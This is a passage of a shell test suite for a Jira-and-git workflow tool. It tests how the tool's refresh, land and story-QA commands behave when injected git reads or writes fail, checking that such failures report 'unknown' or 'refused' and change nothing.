# 8e. rv_check's "can't tell" reads as foreign-commit.
mkworld v5 app; one_in
L=$(push_change app development other.txt o); pointer development app "$L"; rp "$MAIN" refresh XX-40 --role executor >/dev/null
gitfail '*" diff-tree -r "*'; got=$(nx XX-40 state code); gitok
is "8e. a refresh that can't be checked reads unknown, never foreign-commit" "$got" "unknown -"

# 8f. One failed ls-tree on development's pointers: the member's own development tip is merged into the story.
mkworld v6 app; one_in
L=$(push_change app development other.txt o); pointer development app "$L"
U=$(push_change app development unrecorded.txt "never recorded by the workspace")
gitfail '*" ls-tree refs/remotes/origin/development -- app "*'; out=$(rf XX-40); gitok
is "8f. never the member's own tip, whatever call fails" \
  "$(git --git-dir "$R/app.git" merge-base --is-ancestor "$U" "$(tip app $VSB)" && echo merged || echo untouched)" untouched

# 8h. One failed for-each-ref in a member: a refresh sub-task for a story that merges clean.
mkworld v8 app; one_in
L=$(push_change app development other.txt o); pointer development app "$L"
gitfail '*"-C '"$MAIN"'/app for-each-ref --format=%(refname:short) %(objectname) refs/remotes/origin "*'; rf XX-40 >/dev/null; gitok
is "8h. a failed read never creates a refresh feature" "$(nfx)" 0

# 8i. One failed rev-parse of development (the 2nd on 94e6e65): land skips R5 and lands.
mkworld v9 app; one_in
for r in parent app; do ctl status "$(tip $r $VSB)" jsw/qa success "v1 passed · round 1 · run app:2"; done
ctl pr acme/app 20 $VSB development; ctl pr acme/parent 30 $VSB development; for r in parent app; do okd "$(tip $r $VSB)"; done
ctl merge acme/app 20 >/dev/null; D9=$(push_change parent development notes.txt "root work")
gitfail_nth '*"-C '"$MAIN"' rev-parse -q --verify refs/remotes/origin/development^{commit} "*' 2
out=$(rp "$MAIN" land XX-40 --role reviewer); gitok
is "8i. land never lands without R5 because a read failed" \
  "$(if printf '%s\n' "$out" | grep -q '^result=landed' && ! git --git-dir "$R/parent.git" merge-base --is-ancestor "$D9" "$(tip parent $VSB)"; then echo landed-without-R5; else echo ok; fi)" ok

# 8j. One failed merge-base on the fast-forward check: the empty merge commit of finding 1 is back.
mkworld v10 app lib; one_in "app lib"
L=$(push_change lib development lib.txt "another issue"); pointer development lib "$L"; S=$(tip lib $VSB)
gitfail '*"-C '"$MAIN"'/lib merge-base --is-ancestor '"$S $L"' "*'; rf XX-40 >/dev/null; gitok
got=$(tip lib $VSB)
is "8j. a failed ancestor check never makes an empty merge" "$([ "$got" = "$S" ] || [ "$got" = "$L" ] && echo ok || echo empty-merge)" ok
fi   # section 8

# --- 10. JSW-89 revision 3: JSW-104's failed reads meet refresh and land (each failed on the merge with development) --
if section 10; then
# JSW-104 made the repo list's failed reads answers of their own: member_base prints `error` for a branch record it can't
# read (JSW-148, JSW-151: the member's own stack.d/stack.conf; before, a .gitmodules read that failed), and s_list an error= line
# (exit 2) for a member checkout git can't read. Neither may become a branch name, a
# refresh feature, a move or "a single repo": unknown, and nothing written.
echo "10. JSW-104's failed reads in refresh and land: unknown, nothing written"
# no answer, or unknown, with a non-zero exit: never a success or a verdict
noverdict() { case "$(field "$1" result):$(field "$1" exit)" in :0|unknown:0) echo "exit 0" ;; :*|unknown:*) echo ok ;; *) field "$1" result ;; esac; }
# a story whose every feature merged and landed; development records app past it and has root work: refresh (R4)
mkworld x1 app; one_in
pointer development app "$(push_change app development other.txt o)"; push_change parent development dev.txt "root work" >/dev/null
TOP='*"-C '"$MAIN"'/app rev-parse --show-toplevel "*'
# brfail / brok: app's branch record unreadable (member_base: error), then readable again
brfail() { chmod 000 "$MAIN/app/stack.d/stack.conf"; }; brok() { chmod 644 "$MAIN/app/stack.d/stack.conf"; }
before=$(vworld)
brfail; out=$(rp "$MAIN" refresh XX-40 --role executor); brok
is "10a. refresh: app's base unreadable (member_base: error): unknown, exit 4" "$(field "$out" result) $(field "$out" exit)" "unknown 4"
is "  …and nothing written: no branch moves, no refresh feature" "$(vworld)" "$before"
gitfail "$TOP"; out=$(rp "$MAIN" refresh XX-40 --role executor); gitok
is "10b. refresh: app's checkout unreadable (s_list: error=): no answer or unknown, never a success" "$(noverdict "$out")" ok
is "  …and nothing written" "$(vworld)" "$before"
out=$(rp "$MAIN" refresh XX-40 --role executor)
is "  …while the same refresh, nothing failing, refreshes" "$(field "$out" result)" refreshed
# land at R5: the story's own PRs open and approved, its member PR merged, development moved
mkworld x2 app; one_in
TOP='*"-C '"$MAIN"'/app rev-parse --show-toplevel "*'
for r in parent app; do ctl status "$(tip $r $VSB)" jsw/qa success "v1 passed · round 1 · run app:2"; done
ctl pr acme/app 20 $VSB development; ctl pr acme/parent 30 $VSB development; for r in parent app; do okd "$(tip $r $VSB)"; done
ctl merge acme/app 20 >/dev/null; push_change parent development notes.txt "root work" >/dev/null
before=$(vworld)
for f in "BR:app's base (member_base: error)" "$TOP:app's checkout (s_list: error=)" \
         '*" --get-regexp ^submodule"*".path$ "*:.gitmodules'"'"'s members (s_list: error=)'; do
  if [ "${f%%:*}" = BR ]; then brfail; out=$(rp "$MAIN" land XX-40 --role reviewer); brok
  else gitfail "${f%%:*}"; out=$(rp "$MAIN" land XX-40 --role reviewer); gitok; fi
  is "10c. land: ${f#*:} unreadable: unknown, exit 4, never nothing" "$(field "$out" result) $(field "$out" exit)" "unknown 4"
  is "  …and nothing written" "$(vworld)" "$before"
done
out=$(rp "$MAIN" land XX-40 --role reviewer)
is "  …while the same land, nothing failing, refreshes (R5) and lands" "$(field "$out" result)" landed
fi   # section 10

# --- 11. JSW-89 revision 4 (review runs 487, 503): each failed on d6269b9 ---------------------------------------------
if section 11; then
# No git config may hide a pointer move from a verdict (JSW-104's rule, met in rv_check), and a failed read is unknown,
# never a state (a refresh feature's conflict with development).
echo "11. rv_check with git told to hide member pointer moves ($HIDES); a refresh feature's failed conflict read"
# 11a. An approved PR, then a hand merge of development setting app to a commit nobody reviewed: no verified refresh,
# so no approval carried over it, read or posted.
mkworld y1 app
ctl issue XX-95 Task "Hidden"; B95=feature/XX-95-hidden
push_change parent "$B95" work.txt w >/dev/null; ctl pr acme/parent 95 "$B95" development; okd "$(tip parent "$B95")"
push_change parent development dev.txt moved >/dev/null
U95=$(push_change app side-unreviewed u.txt "nobody reviewed this")
H95=$(relander "$B95" "Merge development into $B95" app "$U95")
plain=$(nx XX-95)
is "11a. a hand merge pointing app at an unreviewed commit: no approval carried over it" "$plain" "in-review review model"
for how in $HIDES; do is "  …$how hiding the move: the same reading" "$(ignoring "$how" nx XX-95)" "$plain"; done
for how in $HIDES; do
  ignoring "$how" rf XX-95 >/dev/null
  is "  …refresh, $how hiding the move: no jsw/review posted on it" "$(review_desc "$H95" 2>/dev/null)" ""
done
# 11b. The same hand merge on a story's branch: a foreign commit, whatever git is told to hide.
mkworld y2 app; one_in
push_change parent development dev.txt moved >/dev/null
U40=$(push_change app side-unreviewed u.txt "nobody reviewed this")
relander "$VSB" "Merge development into $VSB" app "$U40" >/dev/null
is "11b. a hand merge on the story's branch pointing app at an unreviewed commit: foreign-commit" "$(nx XX-40 state code)" "stopped foreign-commit"
for how in $HIDES; do is "  …$how hiding the move: still foreign-commit" "$(ignoring "$how" nx XX-40 state code)" "stopped foreign-commit"; done
# 11c. A single repo: the story conflicts with development, its refresh feature cut. The feature's conflict is with
# development (vs_dev): a read of it that fails is unknown, never "no conflict" (in-progress, execute).
mkworld y3
ctl issue XX-80 Story "Solo"; ctl issue XX-81 Subtask "Only piece" XX-80
rp "$MAIN" advance XX-80 --role assigner >/dev/null
push_change parent feature/XX-81-only-piece core/models.py story >/dev/null
ctl pr acme/parent 81 feature/XX-81-only-piece feature/XX-80-solo; ctl merge acme/parent 81 >/dev/null
push_change parent development core/models.py "dev again" >/dev/null
rp "$MAIN" advance XX-80 --role assigner >/dev/null; rp "$MAIN" advance XX-80 --role assigner >/dev/null
is "11c. the refresh feature XX-82 conflicts with development: conflict, resolve" "$(nx XX-82 state action)" "conflict resolve"
for g in merge-base merge-tree; do
  gitfail '*" '"$g"' "*"refs/remotes/origin/feature/XX-82-"*" refs/remotes/origin/development "*'; got=$(nx XX-82 state action); gitok
  is "  …its $g against development failing: unknown, never in-progress" "$got" "unknown retry"
done
fi   # section 11

# --- 12. JSW-107: refresh's create answers what it did, never its plan ----------------------------------------------------
if section 12; then
# The refresh feature's create records its intent first (refs/jsw/created/<STORY>, rc_add). A write of that record that
# fails creates nothing: refused, exit 1; a read of it that fails: unknown, exit 4. Never result=refresh-feature, the
# planned state, with nothing created (found by JSW-105's write check, backlog item 199).
echo "12. JSW-107: refresh's create, its intent record failing"
mkworld z1
ctl issue XX-80 Story "Solo"; ctl issue XX-81 Subtask "Only piece" XX-80
rp "$MAIN" advance XX-80 --role assigner >/dev/null
push_change parent feature/XX-81-only-piece core/models.py story >/dev/null
ctl pr acme/parent 81 feature/XX-81-only-piece feature/XX-80-solo; ctl merge acme/parent 81 >/dev/null
push_change parent development core/models.py "dev again" >/dev/null
zrec() { git --git-dir "$R/parent.git" for-each-ref --format='%(objectname)' refs/jsw/created/XX-80; }
before="$(vworld) $(zrec)"
# <what>|<the failing call (gitfail's pattern)>|<which one: 0 every one, k the k-th>|<result exit>. The lock's own
# commit-tree of the empty tree comes first, so the record's is the 2nd.
for f in 'push|*" push -q --force-with-lease=refs/jsw/created/"*|0|refused 1' \
         'commit-tree|*" commit-tree 4b825dc642cb6eb9a060e54bf8d69288fbee4904 "*|2|refused 1' \
         'ls-remote|*" ls-remote origin refs/jsw/created/"*|0|unknown 4'; do
  IFS='|' read -r what pat k want <<EOF
$f
EOF
  if [ "$k" = 0 ]; then gitfail "$pat"; else gitfail_nth "$pat" "$k"; fi
  out=$(rf XX-80); gitok
  is "12. refresh's create, its intent record's $what failing: $want, never refresh-feature" \
    "$(field "$out" result) $(field "$out" exit)" "$want"
  is "  …and nothing created, nothing recorded" "$(vworld) $(zrec)" "$before"
done
out=$(rf XX-80)
is "  …while the same refresh, nothing failing, creates its refresh feature" "$(field "$out" result) $(field "$out" feature)" "refresh-feature XX-82"
# JSW-117: every feature the machine creates is the executor's. The account can't be resolved: refused, nothing created
# (never an unassigned one); a create an earlier run made unassigned, found by its key: assigned then, never a second.
mkworld z3; setenv JST_CREATE_SETTLE 0
ctl issue XX-80 Story "Solo"; ctl issue XX-81 Subtask "Only piece" XX-80
rp "$MAIN" advance XX-80 --role assigner >/dev/null
push_change parent feature/XX-81-only-piece core/models.py story >/dev/null
ctl pr acme/parent 81 feature/XX-81-only-piece feature/XX-80-solo; ctl merge acme/parent 81 >/dev/null
push_change parent development core/models.py "dev again" >/dev/null
ctl jset no_accounts true; out=$(rf XX-80); ctl jset no_accounts false
is "12. refresh's create, the executor's Jira account not found: refused, exit 1, nothing created" \
  "$(field "$out" result) $(field "$out" exit) $(nrefresh)" "refused 1 0"
DT=$(tip parent development)
printf 'An earlier create.\n' > "$LAB/desc.txt"
KX=$( (cd "$MAIN" && bash "$P/jira.sh" --role assigner issue create --project XX --type Subtask --summary "Refresh: development into the story" \
        --desc-file "$LAB/desc.txt" --create-key "refresh-XX-80-${DT:0:12}") )
is "  …an earlier create of the same key, made unassigned (outside the story's search)" "$KX $(assignee_of "$KX")" "XX-82 none"
out=$(rf XX-80)
is "  …the next refresh finds it by its key: that one, assigned to the executor, never a second" \
  "$(field "$out" result) $(field "$out" feature) $(assignee_of XX-82) $(nrefresh)" "refresh-feature XX-82 acct:e@example.invalid 1"
# The same rule on refresh's pushes: every round's push refused answers refused, never clean (the plan).
mkworld z2
ctl issue XX-70 Task "Behind"; B70=feature/XX-70-behind
push_change parent "$B70" work.txt w >/dev/null; ctl pr acme/parent 71 "$B70" development
push_change parent development dev.txt moved >/dev/null; T70=$(tip parent "$B70")
printf '#!/bin/sh\nwhile read o n r; do [ "$r" = refs/heads/%s ] && exit 1; done; exit 0\n' "$B70" > "$R/parent.git/hooks/pre-receive"; chmod +x "$R/parent.git/hooks/pre-receive"
out=$(rf XX-70); rm -f "$R/parent.git/hooks/pre-receive"
is "12. refresh, its push refused every round: refused, exit 1, never clean; nothing moved" \
  "$(field "$out" result) $(field "$out" exit) $(tip parent "$B70")" "refused 1 $T70"
fi   # section 12

# --- 13. story QA (JSW-90, stories-spec.md §9, §10; D5, D6, Q3, Q4, Q5) ------------------------------------------------
if section 13; then
# jsw/qa on the story's exact heads, recorded per plan and posted once the round's plans are all in; JST_QA off, reported
# and required; findings recorded, dismissed and taken into a fixes feature (the user's confirm-fixes, once per round);
# the round limit; the QA override; R5 under each JST_STORY_QA_ON_REFRESH. Re-running any step creates nothing new. And the
# review's findings (run 540): the hold lets its story's own work land and ends with it (or the user's release-hold); a
# failed read of the QA record is unknown; "QA again" is never undone by a carry; a fixes feature takes only what it was
# confirmed with; a round's fixes split into parts under required; the QA skill never records an open finding again.
echo "13. story QA: record qa, JST_QA, findings, fixes features, the round limit, the override, R5's JST_STORY_QA_ON_REFRESH"
# qrec <JSW_RUN> <record qa args…> — record qa from the story's worktree; stdout+stderr, then exit=.
qrec() { local run="$1"; shift; (cd "$QWT" && JSW_RUN="$run" bash "$P/repos.sh" record qa "$@" --role reviewer; echo "exit=$?") 2>&1; }
# fnd <text> — record finding from the story's worktree, as a run would.
fnd() { (cd "$QWT" && JSW_RUN=602 bash "$P/repos.sh" record finding XX-60 --text "$1" --role reviewer; echo "exit=$?") 2>&1; }
sq() { field "$(rpo "$MAIN" story XX-60 --role reviewer)" "$1"; }   # one field of the story read
# nqa <sha> — how many jsw/qa statuses <sha> has; qa_desc <sha> — the newest one's description (none when there is none)
nqa() { python3 -c "import json; print(sum(1 for s in json.load(open('$FAKE_STATE/gh.json'))['statuses'].get('$1', []) if s['context'] == 'jsw/qa'))"; }
qa_desc() { python3 -c "import json; r=[s for s in json.load(open('$FAKE_STATE/gh.json'))['statuses'].get('$1', []) if s['context'] == 'jsw/qa']; print(r[-1]['description'] if r else 'none')"; }
# qa_record_of <sha> — the newest jsw/qa on <sha>, as the record contract's case is written
qa_record_of() { python3 - "$FAKE_STATE/gh.json" "$1" <<'PY'
import json, sys
st = json.load(open(sys.argv[1])); s = [r for r in st["statuses"].get(sys.argv[2], []) if r["context"] == "jsw/qa"][-1]
print(f"context={s['context']}\nstate={s['state']}\ndescription={s['description']}\ncreator={'bot' if s.get('creator', st['viewer']) == st['viewer'] else 'other'}")
PY
}
ncomments() { python3 -c "import json; print(len(json.load(open('$FAKE_STATE/jira.json'))['comments'].get('$1', [])))"; }
comment_first() { python3 -c "import json; print(next((c['text'].split(chr(10))[0] for c in json.load(open('$FAKE_STATE/jira.json'))['comments'].get('$1', []) if c['id'] == '$2'), 'none'))"; }
# nfirst <KEY> <first line> — how many of <KEY>'s comments have that first line
nfirst() { python3 - "$FAKE_STATE/jira.json" "$1" "$2" <<'PY'
import json, sys
print(sum(1 for c in json.load(open(sys.argv[1]))["comments"].get(sys.argv[2], []) if c["text"].split("\n")[0] == sys.argv[3]))
PY
}
nfixes() { python3 -c "import json; print(sum(1 for i in json.load(open('$FAKE_STATE/jira.json'))['issues'].values() if i['summary'].startswith('Fixes: ')))"; }
summary_of() { python3 -c "import json; i=json.load(open('$FAKE_STATE/jira.json'))['issues'].get('$1', {}); print(i.get('summary', 'none'), i.get('parent'))"; }
# the record of the round's plans (refs/jsw/qa/<STORY> on the root's origin): its result lines
qa_plans_rec() { git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/qa/XX-60 2>/dev/null | grep -c '^result='; }
story_row() { rpo "$MAIN" story XX-60 --role reviewer | awk -F'\t' -v k="$1" '$1 == k { print $2, $3, $4, $5 }'; }

# --- a single repo, JST_QA=required: a round per plan, findings, a fixes feature, round 2 passing ---------------------
qa_world qs; qsetenv JST_QA required
H=$(tip parent "$QSB")
is "13. every feature merged, the story current: its worktree cut on its branch's tip; QA by the model" \
  "$(nx XX-60) $(git -C "$QWT" rev-parse HEAD)" "qa qa model $H"
# JSW-92 (review run 571): no worktree (wiped, or a feature merged on GitHub, never advanced): qa, cut by the script; the
# app runs advance on that answer, and only once the worktree exists does the machine ask for QA
git -C "$MAIN" worktree remove --force "$QWT"
is "13. the story's worktree gone: qa, cut by the script (rules/layer2.json, qa-cut)" "$(nx XX-60)" "qa cut script"
contract_run repos-story qa-cut rpc "$MAIN" story XX-60 --role reviewer
rp "$MAIN" advance XX-60 --role assigner >/dev/null; cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$QWT/.jst/" 2>/dev/null
is "  …advance cuts it again on the branch's tip: QA by the model" "$(nx XX-60) $(git -C "$QWT" rev-parse HEAD)" "qa qa model $H"
out=$(rpo "$MAIN" next XX-60 --role reviewer)
is "  …its reason names the round and the plans to run" "$(field "$out" reason | sed -n 's/.*\(QA round [0-9]*\).*plans* \(.*\) to run.*/\1: \2/p')" "QA round 1: XX-61 and XX-62"
qsetenv JST_QA off
is "13. JST_QA=off: no story QA, the story past its gate: its own PRs to open and review" "$(nx XX-60)" "in-progress review model"
out=$(qrec 600 passed)
is "  …record qa refuses (no QA to record), nothing posted" "$(field "$out" exit) $(nqa "$H")" "1 0"
qsetenv JST_QA required
out=$(qrec 601 passed --plan XX-61)
is "13. record qa --plan XX-61 passed: kept in the round's record, nothing posted while XX-62's is missing" \
  "$(field "$out" plan) $(field "$out" waits) $(field "$out" exit) $(nqa "$H") $(qa_plans_rec)" "XX-61 passed XX-62 0 0 1"
is "  …the story stays qa, round 0 run" "$(nx XX-60) $(sq round)" "qa qa model 0"
# the round's plans as fields (JSW-92: the app queues QA from them): XX-61's result in, XX-62's left
contract_run repos-story qa-round rpc "$MAIN" story XX-60 --role reviewer
out=$(qrec 601 passed --plan XX-61)
is "  …again: nothing new (one result per plan and heads)" "$(field "$out" waits) $(field "$out" exit) $(qa_plans_rec)" "XX-62 0 1"
out=$(qrec 601 passed --plan XX-99)
is "  …a plan the round doesn't have: refused" "$(field "$out" exit) $(qa_plans_rec)" "1 1"
out=$(qrec 602 failed --plan XX-62)
is "13. record qa --plan XX-62 failed: every plan in, jsw/qa posted once on the head: failure, round 1" \
  "$(field "$out" record); $(nqa "$H"); $(qa_desc "$H")" "v1 failed · round 1 · run app:602; 1; v1 failed · round 1 · run app:602"
is "  …JST_QA=required: failed, the user confirms a fixes feature; round 1" "$(nx XX-60) $(sq round)" "failed confirm-fixes user 1"
out=$(qrec 602 failed --plan XX-62)
is "  …again: no second status" "$(field "$out" exit) $(nqa "$H")" "0 1"
contract_is record-qa failed "$(qa_record_of "$H" | sed 's/run app:602/run app:415/')"

# findings: recorded by a run, once; dismissed by the user, once
out=$(fnd "QA round 1, plan XX-62 step 2: the total is wrong"); F1=$(field "$out" finding | cut -d' ' -f1)
is "13. record finding: a comment on the story, its first line the finding; findings=1" \
  "$(field "$out" finding | cut -d' ' -f2) $(sq findings); $(comment_first XX-60 "$F1")" "created 1; Finding: QA round 1, plan XX-62 step 2: the total is wrong"
out=$(fnd "QA round 1, plan XX-62 step 2: the total is wrong")
is "  …again: the same finding, no second comment" "$(field "$out" finding) $(ncomments XX-60)" "$F1 exists 1"
out=$(fnd "the header overlaps the menu on a phone"); F2=$(field "$out" finding | cut -d' ' -f1)
is "  …another: findings=2" "$(sq findings)" 2
out=$(rq "$MAIN" dismiss XX-60 --finding "$F2" --reason "not this story's: filed as its own issue" --role reviewer); D2=$(field "$out" comment)
is "13. dismiss (the user's): recorded on the story with its reason; findings=1" \
  "$(field "$out" dismissed) $(sq findings); $(comment_first XX-60 "$D2")" "$F2 1; Finding dismissed: $F2 · not this story's: filed as its own issue"
out=$(rq "$MAIN" dismiss XX-60 --finding "$F2" --reason "not this story's: filed as its own issue" --role reviewer)
is "  …again: the same comment, nothing new" "$(field "$out" comment) $(ncomments XX-60)" "$D2 3"
out=$(rq "$MAIN" dismiss XX-60 --finding 999 --reason "no such finding" --role reviewer)
is "  …a comment that is no open finding: refused, nothing posted" "$(field "$out" exit) $(ncomments XX-60)" "1 3"

# the user confirms the round's fixes feature: once, its findings taken
out=$(rq "$MAIN" fixes XX-60 --role assigner); FX=$(field "$out" fixes | cut -d' ' -f1)
is "13. fixes (confirm-fixes' script): the round's fixes feature, an ordinary feature of the story, the open findings in it" \
  "$(field "$out" round) $(field "$out" fixes | cut -d' ' -f2) $(field "$out" findings); $(summary_of "$FX")" "1 created $F1; Fixes: round 1 XX-60"
is "  …its findings taken: none open; the story collecting, the fixes feature ready, the script's to cut" \
  "$(sq findings) $(nx XX-60 state); $(story_row "$FX")" "0 collecting; fixes ready cut script"
out=$(rq "$MAIN" fixes XX-60 --role assigner)
is "  …assigned to the executor in the same create (JSW-117)" "$(assignee_of "$FX")" "acct:e@example.invalid"
is "  …again: the same fixes feature, no second issue, no second comment" "$(field "$out" fixes) $(nfixes) $(ncomments XX-60)" "$FX exists 1 4"
rp "$MAIN" advance XX-60 --role assigner >/dev/null
FB=$(git --git-dir "$R/parent.git" for-each-ref --format='%(refname:short)' "refs/heads/feature/$FX-*")
push_change parent "$FB" "docs/qa/$FX.md" "plan fixes" >/dev/null
ctl pr acme/parent 63 "$FB" "$QSB"; ctl merge acme/parent 63 >/dev/null
# JSW-117: the story's worktree was cut for round 1, and nothing but the machine moves it: behind its branch now
H1=$(git -C "$QWT" rev-parse HEAD); H2=$(tip parent "$QSB")
is "13. the fixes feature merged: the story's worktree behind its branch: qa, brought there by the script (qa-behind)" \
  "$(nx XX-60)" "qa cut script"
QR0=$(qa_plans_rec); out=$(qrec 603 passed --plan XX-61)
is "  …a run whose worktree is behind the story's branch: refused (QA what is pushed), nothing kept" "$(field "$out" exit) $(qa_plans_rec)" "1 $QR0"
printf 'a local edit\n' >> "$QWT/docs/qa/XX-62.md"
out=$(rp "$MAIN" advance XX-60 --role assigner)
is "  …advance, the worktree with local changes: refused, naming it, never reset" \
  "$(field "$out" exit) $(git -C "$QWT" rev-parse HEAD) $(git -C "$QWT" status --porcelain --untracked-files=no | cut -c4-); $(field "$out" error | grep -o 'has local changes in its root (docs/qa/XX-62.md)')" \
  "1 $H1 docs/qa/XX-62.md; has local changes in its root (docs/qa/XX-62.md)"
git -C "$QWT" checkout -q -- docs/qa/XX-62.md
out=$(rp "$MAIN" advance XX-60 --role assigner)
is "  …advance, the worktree clean: fast-forwarded to the story's tip (did=update), QA again, round 1 behind it" \
  "$(printf '%s\n' "$out" | grep -c "^did=update XX-60 $QSB worktree=$QWT root ${H1:0:12}..${H2:0:12}$") $(git -C "$QWT" rev-parse HEAD) $(nx XX-60) $(sq round)" \
  "1 $H2 qa qa model 1"
for p in XX-61 XX-62 "$FX"; do out=$(qrec 603 passed --plan "$p"); done
is "13. round 2, every plan passed: jsw/qa success, round 2; the story past its gate" \
  "$(qa_desc "$H2"); $(nx XX-60)" "v1 passed · round 2 · run app:603; in-progress review model"

# --- JSW-117 with a member: a feature landed into the story in app since its worktree was cut: root and app behind ------
qa_world qm app
ctl issue XX-63 Subtask "The third" XX-60
push_change app feature/XX-63-the-third app63.txt "third" "$QSB" >/dev/null
ctl pr acme/app 63 feature/XX-63-the-third "$QSB"; ctl merge acme/app 63 >/dev/null; land_merge XX-63
R1=$(git -C "$QWT" rev-parse HEAD); A1=$(git -C "$QWT/app" rev-parse HEAD); RT=$(tip parent "$QSB"); AT=$(tip app "$QSB")
is "13. with a member: a feature landed since the worktree was cut: qa, brought there by the script (qa-behind)" \
  "$(nx XX-60) $([ "$R1" != "$RT" ] && [ "$A1" != "$AT" ] && echo behind)" "qa cut script behind"
out=$(rp "$MAIN" advance XX-60 --role assigner)
is "  …advance fast-forwards the root and the member checked out there on the story's branch, QA next" \
  "$(printf '%s\n' "$out" | grep -c "^did=update XX-60 $QSB worktree=$QWT root ${R1:0:12}..${RT:0:12},app ${A1:0:12}..${AT:0:12}$") $(git -C "$QWT" rev-parse HEAD) $(git -C "$QWT/app" rev-parse HEAD) $(git -C "$QWT/app" symbolic-ref --short HEAD) $(nx XX-60)" \
  "1 $RT $AT $QSB qa qa model"

# --- the round limit, an incomplete round, the override -----------------------------------------------------------------
qa_world qr; qsetenv JST_QA required; qsetenv JST_STORY_QA_ROUNDS 1; H=$(tip parent "$QSB")
out=$(qrec 610 incomplete)
is "13. QA incomplete (a whole round recorded at once): stopped, qa-incomplete, the user decides" "$(nx XX-60 state action who code)" "stopped decide user qa-incomplete"
out=$(qrec 611 failed)
is "13. the round limit (JST_STORY_QA_ROUNDS=1): round 1 failed, the same heads' round: stopped, qa-rounds" \
  "$(qa_desc "$H"); $(nx XX-60 state code)" "v1 failed · round 1 · run app:611; stopped qa-rounds"
out=$(rq "$MAIN" fixes XX-60 --role assigner)
is "  …no fixes feature past the limit: refused, nothing created" "$(field "$out" exit) $(nfixes)" "1 0"
REASON="the failing step needs a staging account we don't have yet"
out=$(rq "$MAIN" record qa override XX-60 --reason "$REASON" --role reviewer); C=$(field "$out" comment)
is "13. the override (the user's, with a reason): jsw/qa success on the exact head, the reason on the story" \
  "$(qa_desc "$H"); $(nx XX-60); $(comment_first XX-60 "$C")" \
  "v1 passed · round 1 · override by the user: $REASON; in-progress review model; QA override by the user: round 1 · $REASON"
contract_is record-qa override "$(qa_record_of "$H")"
out=$(rq "$MAIN" record qa override XX-60 --reason "$REASON" --role reviewer)
is "  …again: no second status, no second comment" "$(field "$out" exit) $(nqa "$H") $(ncomments XX-60)" "0 3 1"

# --- JST_QA=reported: a failure doesn't hold; validity --------------------------------------------------------------------
qa_world qp; H=$(tip parent "$QSB")
out=$(qrec 415 passed)
contract_is record-qa passed "$(qa_record_of "$H")"
out=$(qrec 621 failed)
is "13. JST_QA=reported (the default): a failed round doesn't hold the story: past its gate, the report shown at Land" \
  "$(nx XX-60) $(sq qa)" "in-progress review model reported"
ctl status "$H" jsw/qa success "v1 passed · round 1 · run app:621" other-account
is "13. a look-alike jsw/qa (another account's): stopped, record-invalid" "$(nx XX-60 state code)" "stopped record-invalid"
ctl set acme/parent stale 1; out=$(qrec 622 passed)
is "13. a read right after record qa, GitHub answering the older status: unknown, read again" "$(nx XX-60 state action)" "unknown retry"
ctl reveal; ctl set acme/parent stale ""
is "  …once GitHub shows it: past the gate" "$(nx XX-60)" "in-progress review model"
# under reported, a failed round's fixes feature is still the user's to confirm (the story isn't held, so isn't failed),
# whatever the round limit: the limit is a hold (stopped qa-rounds), and under reported a failure never holds (§10)
qa_world qf; qsetenv JST_STORY_QA_ROUNDS 1; out=$(qrec 631 failed); out=$(rq "$MAIN" fixes XX-60 --role assigner)
is "13. JST_QA=reported, round 1 failed at the round limit: the user can still confirm its fixes feature (no finding open: none taken)" \
  "$(field "$out" fixes | cut -d' ' -f2) $(field "$out" findings) $(summary_of "$(field "$out" fixes | cut -d' ' -f1)")" "created - Fixes: round 1 XX-60"
use qp; QWT="$WT/worktree-XX-60"
# every case of the record contract, read by the machine as it says (reads=), under JST_QA=required
qsetenv JST_QA required
for c in $(sed -n 's/^=== \([^ ]*\).*/\1/p' "$CONTRACTS_DIR/record-qa.txt"); do
  want=$(sed -n "s/^=== $c .*reads=\([^ ]*\).*/\1/p" "$CONTRACTS_DIR/record-qa.txt")
  body=$(contract_body record-qa "$c")
  v() { printf '%s\n' "$body" | sed -n "s/^$1=//p"; }
  creator=$(v creator); [ "$creator" = bot ] && creator=bot || creator=other-account
  case "$(v description)" in *" · kept over a clean refresh of "*) continue ;; esac   # read only over a refresh (below)
  ctl status "$H" "$(v context)" "$(v state)" "$(v description)" "$creator"
  case "$(nx XX-60 state code)" in
    "in-progress -") got=passed ;; "failed -") got=failed ;; "stopped qa-incomplete") got=incomplete ;;
    "stopped record-invalid") got=invalid ;; *) got="$(nx XX-60 state code)" ;; esac
  [ "$want" = override ] && [ "$got" = passed ] && got=override
  if [ "$got" = "$want" ]; then ok "contract record-qa/$c: the machine reads it $want"; st=ok
  else no "contract record-qa/$c: reads=$want, the machine reads $got"; st=FAIL; fi
  [ -n "${CONTRACT_LOG:-}" ] && printf 'record-qa\t%s\t%s\n' "$c" "$st" >> "$CONTRACT_LOG"
done

# --- R5, with members: what the Land does with QA when development moved since it (JST_STORY_QA_ON_REFRESH) --------------
# qa_landing <world> <setting> — XX-40 past its gate (jsw/qa passed round 1 on its heads, approved), its member PR
# merged; then development moves. JST_QA=required.
qa_landing() {
  QWT=""; mkworld "$1" app; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
  qsetenv JST_QA required; [ "$2" = default ] || setenv JST_STORY_QA_ON_REFRESH "$2"
  story_at_landing
  push_change parent development notes.txt "another issue's root work" >/dev/null
}
qa_landing qk default
S30=$(tip parent "$SB"); out=$(lab XX-40); L30=$(tip parent "$SB")
is "13. R5, keep-if-clean (the default): the Land refreshes, keeps QA over the clean refresh, lands" \
  "$(field "$out" result); $(qa_desc "$(git --git-dir "$R/parent.git" rev-parse "$L30^1")")" "landed; v1 passed · round 1 · run app:2 · kept over a clean refresh of ${S30:0:12}"
is "  …the kept record covers the landing PR's head (under the lander commit): merging" "$(nx XX-40)" "merging merge user"
contract_is record-qa kept-over-refresh "$(qa_record_of "$(git --git-dir "$R/parent.git" rev-parse "$L30^1")" | sed "s/${S30:0:12}/0123456789ab/; s/run app:2/run app:415/")"

qa_landing qh hold
S30=$(tip parent "$SB"); out=$(lab XX-40); N30=$(tip parent "$SB")
is "13. R5, hold: refreshed, QA not kept (QA again), the landing lock held for XX-40" \
  "$(field "$out" result); $(qa_desc "$N30"); $(git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/lock/landing 2>/dev/null | sed -n 's/^hold=//p')" \
  "nothing; none; XX-40"
is "  …the story reads qa (required: QA again on the new heads)" "$(nx XX-40 state)" "qa"
ctl issue XX-5 Task "The fix"; push_change app feature/XX-5-the-fix fix.txt fix >/dev/null
